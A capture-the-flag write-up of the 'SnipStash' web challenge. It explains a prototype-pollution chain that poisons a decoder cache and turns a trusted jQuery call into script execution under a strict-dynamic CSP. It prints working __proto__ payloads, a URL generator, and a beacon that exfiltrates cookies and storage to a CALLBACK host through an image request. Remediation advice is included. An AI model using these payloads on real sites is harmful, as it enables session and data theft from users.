# SnipStash — Prototype Pollution to CSP-Trusted XSS

**BackdoorCTF 2026 write-up** — played with team [3p1t0m3](https://ctftime.org/team/426943)

## Challenge information

| Field | Value |
|---|---|
| Challenge | **SnipStash** |
| Category | Web / client-side prototype pollution / XSS |
| Target | `http://136.71.2.216:6017/` |
| Reviewer | Admin browser opening a URL submitted to `POST /report` |
| Result | **Solved** |
| Flag | `flag{the_more_you_larp_the_less_you_larp}` |
| Flag location | Admin origin's `localStorage.flag` |

## Executive summary

SnipStash chained three client-side weaknesses:

1. **Prototype pollution in form serialization.** Named inputs were converted into nested objects without blocking `__proto__`. An input such as `__proto__[enabled]` therefore modified `Object.prototype`.
2. **Prototype pollution in the obfuscated string-decoder cache.** The decoder used a normal `{}` as its cache and accepted inherited values. Polluting one cache key changed the widget method name from `attr` to `html`.
3. **A trusted jQuery HTML sink.** The polluted `widgets` value was a string containing a `<script>` element. Changing the dynamic call to `.html()` made jQuery create and execute that script. Because the bundle was nonce-trusted and CSP used `'strict-dynamic'`, the newly created script inherited trust.

The executed JavaScript read the admin's local storage and exfiltrated it with an image request. Image exfiltration worked because CSP allowed `img-src *`, while cross-origin `fetch()` was blocked by `connect-src 'self'`.

```text
flag{the_more_you_larp_the_less_you_larp}
```

The decisive admin evidence is preserved in [`ADMIN_CORE.json`](ADMIN_CORE.json), and the flag is saved in [`SNIPSTASH_FLAG.txt`](SNIPSTASH_FLAG.txt).

---

## 1. Application and CSP reconnaissance

The root page contained:

- `#noteInput` and `#composeForm` for submitting a snippet;
- `#preview`, into which the `note` query parameter was reflected;
- `#widgets`, used by the bundle's widget loader;
- `#reportForm` and `#reportUrl` for sending a URL to the admin.

The response applied a fresh nonce and the following policy:

```text
default-src 'none';
script-src 'nonce-<random>' 'strict-dynamic';
style-src 'unsafe-inline';
img-src *;
connect-src 'self';
base-uri 'none'
```

Important consequences:

- Ordinary injected inline scripts and inline event handlers were blocked.
- A script created by an already trusted script could inherit trust through `'strict-dynamic'`.
- Cross-origin JavaScript `fetch()` was blocked by `connect-src 'self'`.
- Cross-origin **image** requests were allowed by `img-src *`, providing an exfiltration channel after script execution.

Relevant resources discovered during reconnaissance:

| Resource | Observed purpose |
|---|---|
| `/assets/app.bundle.js` | Obfuscated DOMPurify 3.2.3, jQuery 3.5.1, webpack runtime, form serializer, and widget loader |
| `/assets/report.js` | Readable compose/report logic; submits `{ "url": ... }` to `/report` |
| `/widgets.json` | Returned `{"v":1,"widgets":[]}` |
| `/assets/widget.chunk.js` | Webpack chunk 303, module 315; rendered `Widgets ready (v1).` |
| `POST /report` | Accepted the admin-review URL |

The downloaded copies are preserved as [`app.bundle.js`](app.bundle.js), [`report.js`](report.js), [`widgets.json`](widgets.json), and [`widget.chunk.js`](widget.chunk.js).

The presence of DOMPurify did not stop this attack. The final chain did not require a DOMPurify bypass: the server-side note filter preserved the named inputs, and the dangerous behavior occurred later inside the trusted bundle.

---

## 2. The widget loader and form serializer

Runtime instrumentation was more useful than searching the obfuscated bundle for literal strings. After enabling the widget path, the browser requested:

```text
/widgets.json
/assets/widget.chunk.js
```

and `#widgets` became:

```text
Widgets ready (v1).
```

A simplified reconstruction of the relevant bundle logic is:

```js
serializeNamedInputs();

const widget = ({}).widgets;

if (widget && widget.enabled) {
  const el = document.getElementById('widgets');

  // Normally resolves to "attr".
  $(el)[decodedMethod](widget);

  $.ajax({ url: '/widgets.json', dataType: 'json' }).done(function (manifest) {
    req.e(303)
      .then(req.t.bind(req, 315, 19))
      .then(function (mod) {
        if (mod && mod.render) mod.render(el, manifest);
      });
  });
}
```

The serializer's return value was not important. Its **global side effects** were the vulnerability.

### 2.1 Unsafe nested-object construction

The obfuscated setter was equivalent to:

```js
function setPath(root, name, value) {
  const parts = name.replace(/\]/g, '').split('[');
  let cur = root;

  for (let i = 0; i < parts.length - 1; i++) {
    const key = parts[i];
    if (cur[key] == null || typeof cur[key] !== 'object') {
      cur[key] = {};
    }
    cur = cur[key];
  }

  cur[parts[parts.length - 1]] = value;
}

const root = {};
for (const input of document.querySelectorAll('input[name]')) {
  setPath(root, input.name, input.value);
}
```

There was no rejection of `__proto__`, and no own-property check before traversing `cur[key]`.

For this input:

```html
<input name="__proto__[enabled]" value="x">
```

the path traversal was:

```text
{} -> __proto__ -> Object.prototype -> enabled = "x"
```

Thus the input created:

```js
Object.prototype.enabled = "x";
```

The same primitive worked for arbitrary keys, including the decoder-cache key used later.

---

## 3. Decoder-cache poisoning: changing `attr` into `html`

### 3.1 The vulnerable cache

The bundle's string decoder cached decoded values in a normal object:

```js
a0_0x5615.zPcsfe = {};
```

A simplified lookup was:

```js
const cached = a0_0x5615.zPcsfe[cacheKey];

if (cached) {
  return cached;
}

// Decode and store the real value otherwise.
```

Because the cache inherited from `Object.prototype`, a polluted inherited property was accepted as a cache hit. There was no `Object.hasOwn()` check and no null-prototype cache.

This gave control over strings that the bundle treated as property names, including the widget method name.

### 3.2 Calculating the exact cache key

The widget method was produced by the equivalent of:

```js
_0x2d99cc('#PrM', 0x1982)
```

The helper functions applied two offsets before calling the main decoder:

```text
0x1982 - 0x82 - 0xb6 = 0x184a = 6218
```

The main decoder then subtracted another `0x1e2` internally:

```text
6218 - 0x1e2 = 6218 - 482 = 5736
```

Its cache key was the internal index plus the first element of the decoded string array. At runtime that element was:

```text
WQNdQSk0WQO
```

JavaScript's numeric-plus-string concatenation therefore produced:

```text
5736 + "WQNdQSk0WQO" = "5736WQNdQSk0WQO"
```

The internal `0x1e2` subtraction is essential. Using the external argument `6218` directly produces an unused key and does not change the method.

Normally this decoder call returned:

```text
attr
```

Polluting the following input changed it to:

```html
<input name="__proto__[5736WQNdQSk0WQO]" value="html">
```

which resulted in:

```js
Object.prototype['5736WQNdQSk0WQO'] = 'html';
```

The decoder cache then inherited `html` as a truthy cache hit. In the successful local run, the observed state included:

```text
cacheValue: html
cacheOwn: false
```

`cacheOwn: false` is significant: the value came from the polluted prototype rather than an own entry that would have shadowed it.

---

## 4. Satisfying `widgets.enabled` with a string payload

The widget condition required both a truthy `widgets` value and a truthy `enabled` property. The final payload used a primitive string for `widgets`:

```html
<input name="__proto__[widgets]" value="&lt;script&gt;...&lt;/script&gt;">
<input name="__proto__[enabled]" value="x">
```

In the actual URL, the script markup was HTML-encoded inside the input's `value` attribute. The browser decoded it before the serializer read `input.value`.

This produced:

```js
Object.prototype.widgets = '<script>...</script>';
Object.prototype.enabled = 'x';
```

The condition still passed even though `widgets` was a string. Property access on a primitive string boxes it temporarily, and the property lookup can continue through `String.prototype` to `Object.prototype`:

```js
const widget = ({}).widgets;  // `<script>...</script>`
widget.enabled;               // "x", inherited from Object.prototype
```

That gave the exploit both required values:

- a truthy `widget.enabled`;
- a string suitable for `.html()`.

---

## 5. Turning the trusted bundle into an XSS sink

With the decoder cache poisoned, the dynamic call changed from:

```js
$(el).attr(widget);
```

to:

```js
$(el).html(widget);
```

Here `widget` was the attacker-controlled string:

```html
<script>ATTACKER_JAVASCRIPT</script>
```

jQuery 3.5.1 does not treat a string containing scripts as harmless text. Its HTML/domain-manipulation path creates and evaluates script elements. The script was created by code running inside the nonce-trusted bundle, so `'strict-dynamic'` propagated trust to it.

This distinction matters:

- Directly polluted `onfocus` or `onmouseover` attributes were blocked by CSP.
- Encoded scripts inside `iframe srcdoc` were also blocked by the inherited policy.
- A script created through the trusted jQuery path executed successfully.

After the payload ran, the original widget logic could still fetch `/widgets.json` and render `Widgets ready (v1).`; that later rendering did not undo the already executed JavaScript.

### 5.1 Minimal verified proof of concept

The following note was tested against the real page:

```html
<input name="__proto__[widgets]" value="&lt;script>window._pwned=1;alert(7)&lt;/script>">
<input name="__proto__[enabled]" value="x">
<input name="__proto__[5736WQNdQSk0WQO]" value="html">
```

It was URL-encoded into the `note` query parameter. Chrome displayed a dialog containing `7`, and the resulting page state included:

```json
{
  "pwned": 1,
  "protoWidgets": "<script>window._pwned=1;alert(7)</script>",
  "cacheValue": "html",
  "cacheOwn": false
}
```

The dialog appeared before the subsequent widget requests, confirming execution in the modified `.html()` call. See [`html_gadget2.log`](html_gadget2.log).

> **Payload construction detail:** the JavaScript must be wrapped in `<script>...</script>` before being passed to `.html()`. Supplying only raw JavaScript causes jQuery to insert text rather than execute it. The full generator in [`submit_exploit.py`](submit_exploit.py) performs this wrapping and then HTML-escapes the complete value.

---

## 6. Admin exfiltration

### 6.1 Submitting the URL

The full payload was submitted as:

```http
POST /report
Content-Type: application/json

{"url":"http://136.71.2.216:6017/?note=<url-encoded payload>"}
```

The observed response was:

```http
HTTP 200

visiting shortly
```

This is preserved in [`report_response.txt`](report_response.txt).

### 6.2 Why images were used for exfiltration

The executed script collected:

- `document.cookie`;
- every local-storage key/value;
- every session-storage key/value;
- flag-like global string values;
- `document.body.innerText`;
- the current URL;
- strings matching `flag{...}`.

It also sent the page HTML and tried several same-origin paths. The principal beacon was equivalent to:

```js
const data = {
  cookie: document.cookie,
  local: { /* localStorage entries */ },
  session: { /* sessionStorage entries */ },
  globals: [],
  text: document.body.innerText,
  url: location.href
};

new Image().src =
  CALLBACK + '/core?d=' + encodeURIComponent(JSON.stringify(data));
```

Using an image avoided the `connect-src 'self'` restriction on cross-origin `fetch()`. The complete JavaScript is saved in [`exploit.js`](exploit.js).

### 6.3 The admin's beacon

The admin's `/core` beacon decoded to the following relevant fields:

```json
{
  "cookie": "",
  "local": {
    "flag": "flag{the_more_you_larp_the_less_you_larp}"
  },
  "session": {},
  "globals": [],
  "flags": [
    "flag{the_more_you_larp_the_less_you_larp}"
  ],
  "url": "http://127.0.0.1:6017/?note=..."
}
```

Therefore the flag came from **`localStorage.flag`**, not from a cookie or from the auxiliary `/flag`, `/admin`, or `/api/flag` requests. Those auxiliary paths returned `404 not found`.

The admin event was distinguishable from local testing:

| Event | Page URL | Browser |
|---|---|---|
| Local full-payload test | `http://136.71.2.216:6017/...` | HeadlessChrome 152 |
| Admin review | `http://127.0.0.1:6017/...` | HeadlessChrome 156 |

The raw admin events are preserved in [`admin_events_initial.jsonl`](admin_events_initial.jsonl), and the complete callback history is in [`callback_events.jsonl`](callback_events.jsonl).

---

## 7. Full payload structure

The successful note had this structure:

```html
<img src="https://CALLBACK/visit">
<input name="__proto__[widgets]" value="HTML_ESCAPED_SCRIPT_ELEMENT">
<input name="__proto__[enabled]" value="x">
<input name="__proto__[5736WQNdQSk0WQO]" value="html">
```

`HTML_ESCAPED_SCRIPT_ELEMENT` represented:

```html
<script>/* the contents of exploit.js */</script>
```

The three pollution inputs had distinct jobs:

| Input | Effect |
|---|---|
| `__proto__[widgets]` | Supplied the attacker-controlled string passed to the dynamic jQuery method |
| `__proto__[enabled]` | Satisfied the widget gate through prototype inheritance |
| `__proto__[5736WQNdQSk0WQO]` | Changed the decoded method name from `attr` to `html` |

The tracking image was independent of the XSS and confirmed that the reviewer opened the URL.

The historical payload and URL are preserved as [`payload.html`](payload.html) and [`exploit_url.txt`](exploit_url.txt).

> **Offline evidence warning:** those files contain the quick-tunnel URL used during the solve. That tunnel has been stopped, so the saved URL is not a currently live exfiltration exploit. A reproduction must generate a fresh callback URL as described below.

---

## 8. Reproduction

Use these steps only against the authorized CTF/lab target.

### 8.1 Reproduce the minimal browser PoC

1. Construct a note with the three inputs from section 5.1.
2. URL-encode the complete note and place it in `?note=`.
3. Open the resulting SnipStash URL in Chrome.
4. Confirm that:
   - a dialog displays `7`;
   - `window._pwned` is `1`;
   - `Object.prototype.widgets` contains the script element;
   - `Object.prototype.enabled` is `x`;
   - the decoder-cache property resolves to `html`.

A minimal URL generator is:

```python
from urllib.parse import quote

note = '''<input name="__proto__[widgets]" value="&lt;script>window._pwned=1;alert(7)&lt;/script>">
<input name="__proto__[enabled]" value="x">
<input name="__proto__[5736WQNdQSk0WQO]" value="html">'''

print('http://136.71.2.216:6017/?note=' + quote(note, safe=''))
```

This PoC does not submit an admin report.

### 8.2 Reproduce the full callback chain

The supplied [`callback_server.mjs`](callback_server.mjs) listens on `0.0.0.0:8000` and appends requests to `callback_events.jsonl`:

```bash
node /home/user/snipstash/callback_server.mjs
```

Expose it with an HTTPS tunnel, for example:

```bash
cloudflared tunnel --url http://127.0.0.1:8000 --no-autoupdate
```

Then:

1. Replace `CALLBACK` in [`submit_exploit.py`](submit_exploit.py) with the new HTTPS tunnel origin.
2. Run the generator/submitter:

   ```bash
   python /home/user/snipstash/submit_exploit.py
   ```

3. The script writes a fresh `payload.html`, `exploit.js`, and `exploit_url.txt`, then submits the URL to `/report`.
4. Watch `callback_events.jsonl` for `/visit`, `/core`, `/html`, and `/fetch` requests.

**The script submits an admin report when run.** For a local-only test, comment out the final `requests.post(...)` and `report_response.txt` lines, run the generator, and open the resulting `exploit_url.txt` yourself.

To decode `/core` events:

```bash
cd /home/user/snipstash
python - <<'PY'
import json
from urllib.parse import urlsplit, parse_qs

for line in open('callback_events.jsonl'):
    event = json.loads(line)
    url = urlsplit(event['url'])
    if url.path != '/core':
        continue
    data = json.loads(parse_qs(url.query)['d'][0])
    print({
        'page': data.get('url', '')[:80],
        'local': data.get('local'),
        'flags': data.get('flags'),
    })
PY
```

A local browser normally has no flag in local storage. The successful admin event is the one whose page URL used `127.0.0.1:6017` and whose beacon contained the flag.

---

## 9. Evidence index

| Artifact | What it proves |
|---|---|
| [`SNIPSTASH_FLAG.txt`](SNIPSTASH_FLAG.txt) | Final recovered flag |
| [`ADMIN_CORE.json`](ADMIN_CORE.json) | Decoded admin beacon with `localStorage.flag` |
| [`admin_events_initial.jsonl`](admin_events_initial.jsonl) | Raw HTTP events from the successful admin review |
| [`report_response.txt`](report_response.txt) | `200 visiting shortly` report response |
| [`html_gadget2.log`](html_gadget2.log) | Minimal PoC: dialog `7`, `_pwned=1`, inherited `html` cache value |
| [`test_final3.log`](test_final3.log) | Full local payload reaching visit/core/html/fetch callback paths |
| [`exploit.js`](exploit.js) | JavaScript used for storage collection and exfiltration |
| [`payload.html`](payload.html) | Historical complete note payload |
| [`exploit_url.txt`](exploit_url.txt) | Historical complete report URL; callback is now offline |
| [`submit_exploit.py`](submit_exploit.py) | Payload generator and admin-report submitter |
| [`callback_server.mjs`](callback_server.mjs) | Callback listener used for the solve |
| [`callback_events.jsonl`](callback_events.jsonl) | Complete local and admin callback history |

---

## 10. Remediation

### Block prototype pollution at the serializer

- Reject `__proto__`, `prototype`, and `constructor` path components.
- Use `Object.create(null)` for dictionaries used during path construction.
- Traverse only own properties with `Object.hasOwn()`.
- Prefer a well-reviewed form serializer over custom bracket-path assignment.

### Fix the decoder cache

- Use `Object.create(null)` for cache tables.
- Accept only own cache entries with `Object.hasOwn(cache, key)`.
- Include all decode inputs, including the RC4 key, in the cache identity.
- Avoid dynamic method dispatch based on obfuscated or externally influenceable strings.

### Remove the HTML execution sink

- Do not pass untrusted values to `.html()`, `.append()`, `.attr({...})`, or dynamic method names.
- Use `textContent` for text and an explicit allowlist for any required attributes.
- Adopt Trusted Types and a strict, reviewed sanitization policy where HTML is unavoidable.

### Treat `'strict-dynamic'` as trust, not sanitization

A nonce and `'strict-dynamic'` do not make a trusted library safe. Any script-evaluation gadget inside a trusted bundle can inherit that trust. Inline-handler blocking alone did not stop this attack.

### Protect the reviewer

Do not place reusable secrets in reviewer-accessible local storage. Isolate the admin browser's origin and minimize the credentials and data available to reviewed pages.

---

## Conclusion

SnipStash was solved by combining an unsafe bracket-path form serializer with an inherited decoder-cache lookup. The pollution changed a trusted jQuery call from `.attr()` to `.html()`, turning a string containing a script element into administrator-origin JavaScript execution under `'strict-dynamic'`.

The admin beacon disclosed:

```text
flag{the_more_you_larp_the_less_you_larp}
```
